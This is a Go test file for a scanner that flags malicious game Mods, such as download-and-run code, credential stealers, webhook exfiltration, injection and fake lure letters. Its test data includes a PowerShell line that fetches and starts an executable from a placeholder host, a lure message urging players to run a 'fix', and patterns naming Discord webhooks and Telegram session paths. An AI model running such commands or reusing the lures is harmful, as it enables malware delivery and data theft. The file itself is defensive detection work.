package modsec

import (
	"context"
	"encoding/json"
	"os"
	"path"
	"path/filepath"
	"strings"
	"testing"
)

// The fixtures are harmless DLLs built by testdata/dotnet/build-sec.ps1: they only reference
// the APIs and strings a rule looks for (hosts are example.invalid) and are never run.
func fixture(t *testing.T, name string) []byte {
	t.Helper()
	b, err := os.ReadFile(filepath.Join("..", "..", "testdata", "dotnet", "bin", "sec", name+".dll"))
	if err != nil {
		t.Fatal(err)
	}
	return b
}

// modDir makes a Mod folder with files (relative path → content).
func modDir(t *testing.T, files map[string][]byte) string {
	t.Helper()
	dir := t.TempDir()
	for rel, b := range files {
		p := filepath.Join(dir, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, b, 0o644); err != nil {
			t.Fatal(err)
		}
	}
	return dir
}

func scan(t *testing.T, files map[string][]byte) *Report {
	t.Helper()
	r, err := ScanMod(context.Background(), modDir(t, files), "", nil)
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func hit(r *Report, rule string) *Hit {
	for i := range r.Hits {
		if r.Hits[i].Rule == rule {
			return &r.Hits[i]
		}
	}
	return nil
}

func wantHit(t *testing.T, r *Report, rule string, lv Level) *Hit {
	t.Helper()
	h := hit(r, rule)
	if h == nil || h.Level != lv {
		t.Fatalf("want %s %s, got %+v (level %s)", rule, lv, r.Hits, r.Level)
	}
	if len(h.Evidence) == 0 {
		t.Fatalf("%s has no evidence", rule)
	}
	return h
}

func TestDownloadInOneMethodRunInAnother(t *testing.T) {
	r := scan(t, map[string][]byte{"1.6/Assemblies/Mod.dll": fixture(t, "SecDownloadrun")})
	h := wantHit(t, r, RuleDownloadRun, High)
	if !strings.Contains(strings.Join(h.Evidence, "\n"), "Updater.Init") || r.Level != High {
		t.Fatalf("the combination comes from the caller of both: %v", h.Evidence)
	}
}

func TestStealerPathsAndWebhook(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecStealer")})
	wantHit(t, r, RuleDataTheft, High)
	wantHit(t, r, RuleExfil, High)
}

func TestFakeLetterButtonOpensDownload(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecFakeletter")})
	wantHit(t, r, RuleFakeLetter, High)
}

// Hidden code is never a finding by itself: it marks the findings behind it. Here the
// download is called by name and the address is base64.
func TestHiddenCodeMarksFindings(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecHidden")})
	// bytes downloaded and loaded as code; the base64 string decodes to a Telegram bot address
	for _, rule := range []string{RuleDownloadRun, RuleExfil} {
		h := wantHit(t, r, rule, High)
		if !h.Hidden {
			t.Fatalf("%s not marked hidden: %+v", rule, h)
		}
	}
}

func TestPersistenceAcrossMethods(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecPersist")})
	h := wantHit(t, r, RulePersistence, High)
	if !strings.Contains(strings.Join(h.Evidence, "\n"), "Persist.Install") {
		t.Fatalf("evidence %v", h.Evidence)
	}
}

func TestTheftAcrossMethods(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecTheftsplit")})
	h := wantHit(t, r, RuleDataTheft, High)
	if !strings.Contains(strings.Join(h.Evidence, "\n"), "Sync.Run") {
		t.Fatalf("evidence %v", h.Evidence)
	}
}

// What clean Mods were seen doing is information: an obfuscator's marker with the network,
// PowerShell started, a settings dialog button that starts a program, a numeric address, a
// log upload, an invite in a dialog, programs and scripts in the folder.
func TestNoisyCleanIsInformation(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecNoisy"), "Tools/tool.exe": pe(), "setup.ps1": []byte("dotnet build")})
	if len(r.Hits) != 0 || r.Level != Info {
		t.Fatalf("hits %+v level %q", r.Hits, r.Level)
	}
}

func TestInjection(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecInject")})
	wantHit(t, r, RuleInjection, High)
}

// 05 §4.3 security.injection: the name of an injection function asked for by name counts as
// the call; a name that is only compared, as a check of other Mods' code does, is nothing
// (GitHub #116).
func TestRule05InjectionNameOnlyCompared(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecInjectbyname")})
	wantHit(t, r, RuleInjection, High)
	r = scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecInjectname")})
	if len(r.Hits) != 0 || r.Caps&Inject != 0 {
		t.Fatalf("compared names: hits %+v, capabilities %v", r.Hits, r.Caps.Names())
	}
}

// What ordinary Mods do gives no finding: links in a settings window, an update check, an
// "open folder" button and a dialog that opens the Mod's Workshop page.
func TestBenignIsInformation(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecBenign"), "Source/build.bat": []byte("dotnet build\r\n")})
	if len(r.Hits) != 0 || r.Level != Info {
		t.Fatalf("hits %+v level %q", r.Hits, r.Level)
	}
	if r.Caps&Net == 0 || r.Caps&OpenURL == 0 {
		t.Fatalf("capabilities are still listed: %v", r.Caps.Names())
	}
}

// A DLL outside Assemblies/ runs only when loaded by other code: at most medium.
func TestNotLoadedIsCapped(t *testing.T) {
	r := scan(t, map[string][]byte{"Source/bin/Debug/Mod.dll": fixture(t, "SecDownloadrun")})
	h := wantHit(t, r, RuleDownloadRun, Medium)
	if !strings.Contains(strings.Join(h.Evidence, "\n"), "not in an Assemblies folder") {
		t.Fatalf("evidence: %v", h.Evidence)
	}
}

// A copy of a game assembly is never loaded by the game: not rated.
func TestGameAssemblyCopyNotRated(t *testing.T) {
	d := scanBytes("", fixture(t, "SecDownloadrun"))
	d.Name = "Assembly-CSharp"
	r := &Report{DLLs: []FileDLL{{Rel: "Assemblies/Assembly-CSharp.dll", SHA256: d.SHA256}}, dlls: []*DLL{d}}
	r.rate()
	if len(r.Hits) != 0 {
		t.Fatalf("hits %+v", r.Hits)
	}
}

func pe() []byte {
	b := make([]byte, 0x80)
	b[0], b[1] = 'M', 'Z'
	b[0x3c] = 0x40
	copy(b[0x40:], "PE\x00\x00")
	return b
}

func TestProgramFiles(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/a.png": pe()})
	wantHit(t, r, RulePrograms, High) // a program named .png
	r = scan(t, map[string][]byte{"run.bat": []byte("powershell -c Invoke-WebRequest http://example.invalid/x -OutFile x.exe; start x.exe")})
	wantHit(t, r, RulePrograms, High)
	r = scan(t, map[string][]byte{"Tools/tool.exe": pe()})
	if len(r.Hits) != 0 {
		t.Fatalf("a program alone is information: %+v", r.Hits)
	}
	// a renamed DLL backup and a plain build script are information
	r = scan(t, map[string][]byte{"Assemblies/Mod.dll.old": pe(), "Assemblies/Mod.bak": pe(), ".vscode/build.bat": []byte("dotnet build")})
	if len(r.Hits) != 0 {
		t.Fatalf("hits %+v", r.Hits)
	}
}

func TestLetterTextInKeyed(t *testing.T) {
	keyed := []byte(`<?xml version="1.0" encoding="utf-8"?>
<LanguageData>
  <MyMod_LetterText>Your colony file is damaged. Download the fix from http://example.invalid/fix and run it.</MyMod_LetterText>
  <MyMod_SettingsLink>Wiki: https://github.com/example/mod</MyMod_SettingsLink>
</LanguageData>`)
	r := scan(t, map[string][]byte{"Languages/English/Keyed/Mod.xml": keyed})
	h := wantHit(t, r, RuleFakeLetter, Medium)
	if !strings.Contains(h.Evidence[0], "MyMod_LetterText") || len(r.Texts) != 2 {
		t.Fatalf("evidence %v texts %+v", h.Evidence, r.Texts)
	}
	// with code whose dialog buttons open links, the same text is high
	r = scan(t, map[string][]byte{"Languages/English/Keyed/Mod.xml": keyed, "Assemblies/Mod.dll": fixture(t, "SecNoisy")})
	wantHit(t, r, RuleFakeLetter, High)
	// lure words with a link to the Mod's own page are information
	page := []byte(`<LanguageData><MyMod_LetterText>Update available: download it from https://steamcommunity.com/sharedfiles/filedetails/?id=1</MyMod_LetterText></LanguageData>`)
	if r := scan(t, map[string][]byte{"Languages/English/Keyed/Mod.xml": page, "Assemblies/Mod.dll": fixture(t, "SecNoisy")}); len(r.Hits) != 0 {
		t.Fatalf("hits %+v", r.Hits)
	}
}

func TestModifiedCopySimilarity(t *testing.T) {
	a, b := scanBytes("", fixture(t, "SecCopybase")), scanBytes("", fixture(t, "SecCopyextra"))
	if s := Similarity(a, b); s < 0.8 {
		t.Fatalf("similarity %.2f", s)
	}
	if s := Similarity(a, scanBytes("", fixture(t, "SecStealer"))); s != 0 {
		t.Fatalf("a small DLL is not compared: %.2f", s)
	}
	if b.Bits&^a.Bits&(Download|Process) != Download|Process {
		t.Fatalf("the copy's extra bits: %v", (b.Bits &^ a.Bits).Names())
	}
}

func TestCacheByKeyAndSHA(t *testing.T) {
	dir := modDir(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecDownloadrun"), "Assemblies/Copy.dll": fixture(t, "SecDownloadrun")})
	c := newMemCache()
	r1, err := ScanMod(context.Background(), dir, "snap1", c)
	if err != nil {
		t.Fatal(err)
	}
	if len(c.dlls) != 1 || len(r1.DLLs) != 2 {
		t.Fatalf("one DLL by content: %d cached, %d listed", len(c.dlls), len(r1.DLLs))
	}
	os.RemoveAll(dir) // a report under the same key is not read again
	r2, err := ScanMod(context.Background(), dir, "snap1", c)
	if err != nil || r2.Level != High || r2.DLLOf(1) == nil {
		t.Fatalf("cached: %v %+v", err, r2)
	}
}

// A scan cut short at any file stores no report and says nothing about the Mod; the next one
// goes on after the files already read and gives the report of a scan never interrupted.
func TestScanCutShortGoesOn(t *testing.T) {
	letter := []byte("<LanguageData><M_LetterText>Download the fix from http://example.invalid/fix and run it.</M_LetterText></LanguageData>")
	dir := modDir(t, map[string][]byte{
		"About/About.xml": []byte("<ModMetaData/>"), "1.5/Assemblies/A.dll": fixture(t, "SecBenign"),
		"1.6/Assemblies/B.dll": fixture(t, "SecDownloadrun"), "1.6/Assemblies.x": pe(), "1.6/Assemblies-old/C.dll": fixture(t, "SecNoisy"),
		"Languages/English/Keyed/A.xml": letter, "Languages/English/Keyed/B.xml": letter, "Tools/run.bat": []byte("dotnet build"), "z.bin": pe()})
	text := func(r *Report) string {
		b, err := json.Marshal(r)
		if err != nil {
			t.Fatal(err)
		}
		return string(b)
	}
	var all []string // the files read, in order
	var reads []string
	stopAt, cancel := -1, func() {}
	block := make(chan struct{})
	defer close(block)
	hook := func(p string) {
		rel, _ := filepath.Rel(dir, p)
		reads = append(reads, path.Clean(filepath.ToSlash(rel)))
		if len(reads)-1 == stopAt {
			cancel()
			<-block // a read stuck in the OS
		}
	}
	ReadHook.Store(&hook)
	defer ReadHook.Store(nil)
	want, err := ScanMod(context.Background(), dir, "k", newMemCache())
	if err != nil {
		t.Fatal(err)
	}
	all = reads
	if len(all) != 8 {
		t.Fatalf("files read: %v", all)
	}
	for i := range all {
		c := newMemCache()

		ctx, stop := context.WithCancel(context.Background())
		cancel = stop
		reads, stopAt = nil, i
		if r, err := ScanMod(ctx, dir, "k", c); err != context.Canceled || r != nil || len(c.mods) != 0 {
			t.Fatalf("cut short at %s: report %v, error %v, %d stored", all[i], r, err, len(c.mods))
		}
		reads, stopAt = nil, -1
		r, err := ScanMod(context.Background(), dir, "k", c)
		if err != nil || text(r) != text(want) {
			t.Fatalf("cut short at %s, then read: %v\n%s\nwant\n%s", all[i], err, text(r), text(want))
		}
		if len(reads) != len(all)-i || reads[0] != all[i] {
			t.Errorf("cut short at %s, the next scan read %v", all[i], reads)
		}
		if len(c.parts) != 0 {
			t.Error("the Part is kept after the report")
		}
	}
}

func TestClassify(t *testing.T) {
	for s, want := range map[string]Bit{
		"https://discord.com/api/webhooks/1/x":              SWebhook | SURL,
		"https://example.invalid/tools/x.exe":               SPayload | SURL,
		"https://gitlab.com/a/b/-/wikis/home":               SURL,
		"http://203.0.113.5/api":                            SRawIP | SURL,
		"http://192.168.1.2/":                               SURL,
		"加QQ群123456789下载修复补丁":                               SInvite | SLure,
		`C:\Users\x\AppData\Roaming\Telegram Desktop\tdata`: STelegram,
		"Textures/UI/tdataIcon":                             0,
	} {
		if got := classify(s); got != want {
			t.Errorf("%q: %v, want %v", s, got.Names(), want.Names())
		}
	}
	if !trustedHost("https://steamcommunity.com/sharedfiles/filedetails/?id=1") || trustedHost("https://github.com/x/y/releases/download/v1/fix.zip") {
		t.Error("trusted hosts")
	}
}

// Names hidden as character codes are decoded before they are classified and looked up: a
// download to a file and ProcessStartInfo / Process.Start found by their assembly-qualified
// names and run through reflection, from the Mod's constructor, are a high download-run, hidden.
func TestEncodedNamesAndReflectedStart(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecDecoded")})
	h := wantHit(t, r, RuleDownloadRun, High)
	if !h.Hidden || h.Bits&(Process|SShell|Dynamic) != Process|SShell|Dynamic {
		t.Fatalf("hidden %v bits %v", h.Hidden, h.Bits.Names())
	}
	d := r.DLLOf(0)
	if d.ByName&Process == 0 || d.Startup&Net == 0 || r.Net != NetAtStart {
		t.Fatalf("by name %v, startup %v, net %q", d.ByName.Names(), d.Startup.Names(), r.Net)
	}
}

// Names the scan cannot decode: a download and code called by computed names is medium, and
// the calls by computed name mark it hidden.
func TestDynamicInvokeWithDownload(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecDynamic")})
	h := wantHit(t, r, RuleDownloadRun, Medium)
	if !h.Hidden || !strings.Contains(strings.Join(h.Evidence, "\n"), "computed name") {
		t.Fatalf("%+v", h)
	}
}

// 05 §4.3 security.download-run, GitHub #95: a type named in the code and found with
// GetType(name, false), then invoked (an optional dependency's method), beside the network is
// no code named at run time: no finding. The same call with a computed name stays medium.
func TestLiteralTypeNameIsNotComputed(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecNamedtype")})
	if len(r.Hits) != 0 || r.DLLOf(0).Bits&Dynamic != 0 {
		t.Fatalf("a literal type name: hits %+v bits %v", r.Hits, r.DLLOf(0).Bits.Names())
	}
	r = scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecComputedtype")})
	h := wantHit(t, r, RuleDownloadRun, Medium)
	if !strings.Contains(strings.Join(h.Evidence, "\n"), "computed name") {
		t.Fatalf("%+v", h)
	}
}

// A JSON-RPC lookup of a blockchain address's transactions with the network is medium on its own.
func TestBlockchainLookup(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecChain")})
	wantHit(t, r, RuleChain, Medium)
	if r.Level != Medium || r.Caps&SChain == 0 {
		t.Fatalf("level %s caps %v", r.Level, r.Caps.Names())
	}
}

// The network and a DLL loaded from a file in one DLL, on any call path, is medium.
func TestNetworkAndLoadInOneDLL(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, "SecNetload")})
	wantHit(t, r, RuleDownloadRun, Medium)
}

// How a clean Mod's code uses the network is kept for the worth-knowing item: at start when a
// [StaticConstructorOnStartup] type reaches it, else only that it does; never a finding.
func TestNetworkUse(t *testing.T) {
	for name, want := range map[string]NetUse{"SecNetstart": NetAtStart, "SecBenign": NetUses, "SecInject": NetNone} {
		r := scan(t, map[string][]byte{"Assemblies/Mod.dll": fixture(t, name)})
		if r.Net != want {
			t.Errorf("%s: net %q, want %q", name, r.Net, want)
		}
		if name != "SecInject" && (len(r.Hits) != 0 || r.Level != Info) {
			t.Errorf("%s: hits %+v level %s", name, r.Hits, r.Level)
		}
	}
	// a DLL the game does not load says nothing
	if r := scan(t, map[string][]byte{"Source/Mod.dll": fixture(t, "SecNetstart")}); r.Net != NetNone {
		t.Errorf("not loaded: net %q", r.Net)
	}
}

func TestDecodings(t *testing.T) {
	text := func(s string) []string {
		var out []string
		for _, d := range decodings(s) {
			out = append(out, d.kind+": "+d.text)
		}
		return out
	}
	for s, want := range map[string]string{
		"104,116,116,112,115": "character-code: https",
		"104 116 116 112 115": "character-code: https",
		"0x68,0x74,0x74,0x70": "hex character-code: http",
		"68 74 74 70":         "hex character-code: http",
		strings.ReplaceAll("#u0063#u006d#u0064.exe", "#", `\`): `\u-escaped: cmd.exe`, // # for the backslash
		"aHR0cHM6Ly9leGFtcGxlLmludmFsaWQ=":                     "base64: https://example.invalid",
	} {
		if got := text(s); !contains(got, want) {
			t.Errorf("%q: %v, want %q", s, got, want)
		}
	}
	for _, s := range []string{"1, 2, 3", "0,0,0,0", "1.6.4633", "10 20 30 40 50", "12,34", `\u00`} {
		if got := decodings(s); len(got) != 0 {
			t.Errorf("%q decodes: %v", s, text(s))
		}
	}
	// the assembly qualification is not part of the name looked up
	for _, s := range []string{"System.Diagnostics.Process, System", "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral"} {
		if reflected[reflectedName(s)]&Process == 0 {
			t.Errorf("%q not looked up", s)
		}
	}
}

// 05 §5.7 memory-run: a resource decrypted, mapped into memory as native code and called through
// a pointer from a [StaticConstructorOnStartup] type (the re-uploads of 2026-12-06) is high, and
// the encrypted-looking resource marks it likely. A clean binding and detour (a library's entry
// point called by pointer on the same path as memory made writable, no cipher; MonoMod in
// Harmony 2.3+ does this) stays information.
func TestMemoryRunLoader(t *testing.T) {
	r := scan(t, map[string][]byte{"Assemblies/Bridge.dll": fixture(t, "SecMemload")})
	h := wantHit(t, r, RuleMemoryRun, High)
	ev := strings.Join(h.Evidence, "\n")
	if r.Level != High || !h.Hidden || !strings.Contains(ev, "Bridge.Run") || !strings.Contains(ev, "VirtualAlloc") {
		t.Fatalf("level %s hidden %v evidence:\n%s", r.Level, h.Hidden, ev)
	}
	b := scan(t, map[string][]byte{"Assemblies/Binding.dll": fixture(t, "SecMembind")})
	if len(b.Hits) != 0 || b.Level != Info {
		t.Fatalf("clean binding: %+v level %s", b.Hits, b.Level)
	}
	d := b.DLLOf(0)
	if d.Bits&(MapNative|CallPtr) != MapNative|CallPtr || d.Bits&Decrypt != 0 || len(d.Roots) == 0 || d.Roots[0].Bits&(MapNative|CallPtr) != MapNative|CallPtr {
		t.Fatalf("binding bits %v roots %+v", d.Bits.Names(), d.Roots)
	}
}
